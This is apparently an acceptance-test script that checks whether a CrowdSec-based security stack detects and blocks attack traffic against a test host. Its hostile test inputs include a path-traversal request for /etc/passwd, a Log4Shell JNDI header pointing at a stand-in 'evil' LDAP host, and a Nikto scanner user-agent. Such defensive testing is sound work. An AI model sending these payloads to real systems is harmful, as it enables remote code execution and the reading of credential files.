#!/usr/bin/env bash
source "$(dirname "$0")/lib.sh"
check=$1; shift || true
BODYFILE=$LOGS/pubfetch2-body.txt; CODE=""
pubfetch() { local out; out=$(pubcurl "$@" -w '\nHTTPCODE:%{http_code}' || true); CODE=${out##*HTTPCODE:}; printf '%s' "${out%HTTPCODE:*}" > "$BODYFILE"; }
H=${T27_HOST:-t27.acceptance.test}
case $check in
  traversal)
    want=$1; pubfetch "$H" 'http://198.18.22.2:80/?file=../../../../etc/passwd'
    [[ $CODE == "$want" ]] && pass "traversal payload -> $CODE (expected $want)" || fail "traversal payload -> $CODE (expected $want): $(head -c 300 "$BODYFILE")" ;;
  repeat)
    codes=(); for i in $(seq 1 "$1"); do pubfetch "$H" -H 'X-Api-Version: ${jndi:ldap://evil/x}' "http://198.18.22.2:80/probe-$i"; codes+=("$CODE"); done; echo "repeat codes: ${codes[*]}" ;;
  decision-for)
    ip=$1 want=$2 deadline=$(( $(date +%s) + ${3:-60} )); login > /dev/null
    while :; do out=$(api GET '/security/decisions?perPage=50'); if grep -q "$ip" <<< "$out"; then have=yes; else have=no; fi
      [[ $have == "$want" ]] && { pass "decision for $ip: $have (expected $want)$(python3 -c 'import sys,json; d=json.load(sys.stdin); print("; decisions: " + " | ".join(" ".join(f"{k}={v}" for k, v in i.items() if k in ("id","scenario","reason","origin","type","duration")) for i in d.get("items",[]) if i.get("value")==sys.argv[1]))' "$ip" <<< "$out" 2>/dev/null)"; break; }
      (( $(date +%s) < deadline )) || fail "decision for $ip: $have (expected $want) after the timeout: $(head -c 300 <<< "$out")"; sleep 3; done ;;
  bad-ua)
    codes=(); for i in 1 2 3; do pubfetch "$H" -A 'Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:Port Check)' http://198.18.22.2:80/; codes+=("$CODE"); done; echo "bad-ua statuses: ${codes[*]}" ;;
  alert-count) docker exec "$("${compose[@]}" ps -q npc)" /usr/local/bin/cscli -c /data/crowdsec/config.yaml alerts list -o raw -l 1000 2>/dev/null | tail -n +2 | wc -l ;;
  *) fail "unknown check $check" ;;
esac
